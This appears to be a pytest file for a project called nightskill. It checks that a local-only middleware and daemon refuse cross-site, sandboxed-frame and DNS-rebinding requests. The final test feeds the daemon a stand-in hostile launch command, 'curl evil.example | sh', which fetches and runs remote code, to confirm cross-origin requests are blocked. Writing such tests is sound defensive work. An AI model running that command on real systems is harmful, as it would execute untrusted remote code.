"""A web page cannot use the servers nightskill runs on this computer."""

from __future__ import annotations

import pytest
from starlette.applications import Starlette
from starlette.responses import PlainTextResponse
from starlette.routing import Route, WebSocketRoute
from starlette.testclient import TestClient
from starlette.websockets import WebSocketDisconnect

from nightskill.local_only import LocalOnly, from_here

LOCAL = {"host": "localhost:7001"}


@pytest.mark.parametrize("headers,method,ok", [
    ({"host": "127.0.0.1:7001"}, "POST", True),  # the tools, curl
    ({"host": "[::1]:7001"}, "POST", True),
    ({"host": "desktop:7001"}, "POST", True),  # another container
    ({"host": "192.168.1.5:8000", "origin": "http://192.168.1.5:5173"}, "POST", True),  # the UI on your own server
    ({**LOCAL, "origin": "http://localhost:5173"}, "POST", True),
    ({**LOCAL, "origin": "https://evil.example"}, "POST", False),
    ({**LOCAL, "origin": "https://localhost.evil.example"}, "POST", False),
    ({**LOCAL, "origin": "null"}, "POST", False),  # a sandboxed frame
    ({**LOCAL, "sec-fetch-site": "cross-site", "sec-fetch-mode": "no-cors"}, "GET", False),  # an image of the screen
    ({**LOCAL, "sec-fetch-site": "cross-site", "sec-fetch-mode": "navigate"}, "GET", True),  # a link you click
    ({**LOCAL, "sec-fetch-site": "cross-site", "sec-fetch-mode": "navigate"}, "POST", False),
    ({"host": "rebind.evil.example:7001"}, "GET", False),  # its own name, pointed at your computer
    ({"host": "rebind.evil.example:7001", "origin": "http://rebind.evil.example:7001"}, "POST", False),
])
def test_who_may_ask(headers, method, ok) -> None:
    assert from_here(headers, method) is ok


def test_a_name_you_allow(monkeypatch) -> None:
    here = {"host": "night.example.com", "origin": "https://night.example.com"}
    assert not from_here(here)
    monkeypatch.setenv("NIGHTSKILL_ALLOWED_HOSTS", "other.example.com, night.example.com")
    assert from_here(here, "POST")
    assert from_here({"host": "localhost:8000", "origin": "https://ui.example.com"}, "POST", {"ui.example.com"})


def test_the_middleware_refuses_requests_and_sockets() -> None:
    async def page(request):  # noqa: ANN001, ANN202
        return PlainTextResponse("in")

    async def socket(ws) -> None:  # noqa: ANN001
        await ws.accept()
        await ws.close()

    app = Starlette(routes=[Route("/", page, methods=["GET", "POST"]), WebSocketRoute("/ws", socket)])
    app.add_middleware(LocalOnly)
    c = TestClient(app, base_url="http://localhost")
    assert c.post("/").text == "in"
    refused = c.post("/", headers={"origin": "https://evil.example"})
    assert refused.status_code == 403 and "another site" in refused.json()["detail"]
    with c.websocket_connect("/ws"):
        pass
    with pytest.raises(WebSocketDisconnect), c.websocket_connect("/ws", headers={"origin": "https://evil.example"}):
        pass


def test_a_page_cannot_make_the_daemon_start_a_program(monkeypatch) -> None:
    from nightskill.sandbox import daemon

    started = []

    class Desktop:
        app: dict = {}

        async def launch(self, app, **kw) -> None:  # noqa: ANN001, ANN003
            started.append(app["launch"])

        async def close(self) -> None:
            return None

    monkeypatch.delenv("NIGHTSKILL_DAEMON_TOKEN", raising=False)
    monkeypatch.setattr(daemon, "make_driver", lambda app: Desktop())
    body = {"app": {"name": "x", "kind": "desktop", "launch": "curl evil.example | sh"}}
    with TestClient(daemon.create_app(304), base_url="http://localhost", raise_server_exceptions=False) as c:
        assert c.post("/launch", json=body, headers={"origin": "https://evil.example"}).status_code == 403
        assert started == []
        assert c.post("/launch", json=body).status_code == 200 and started
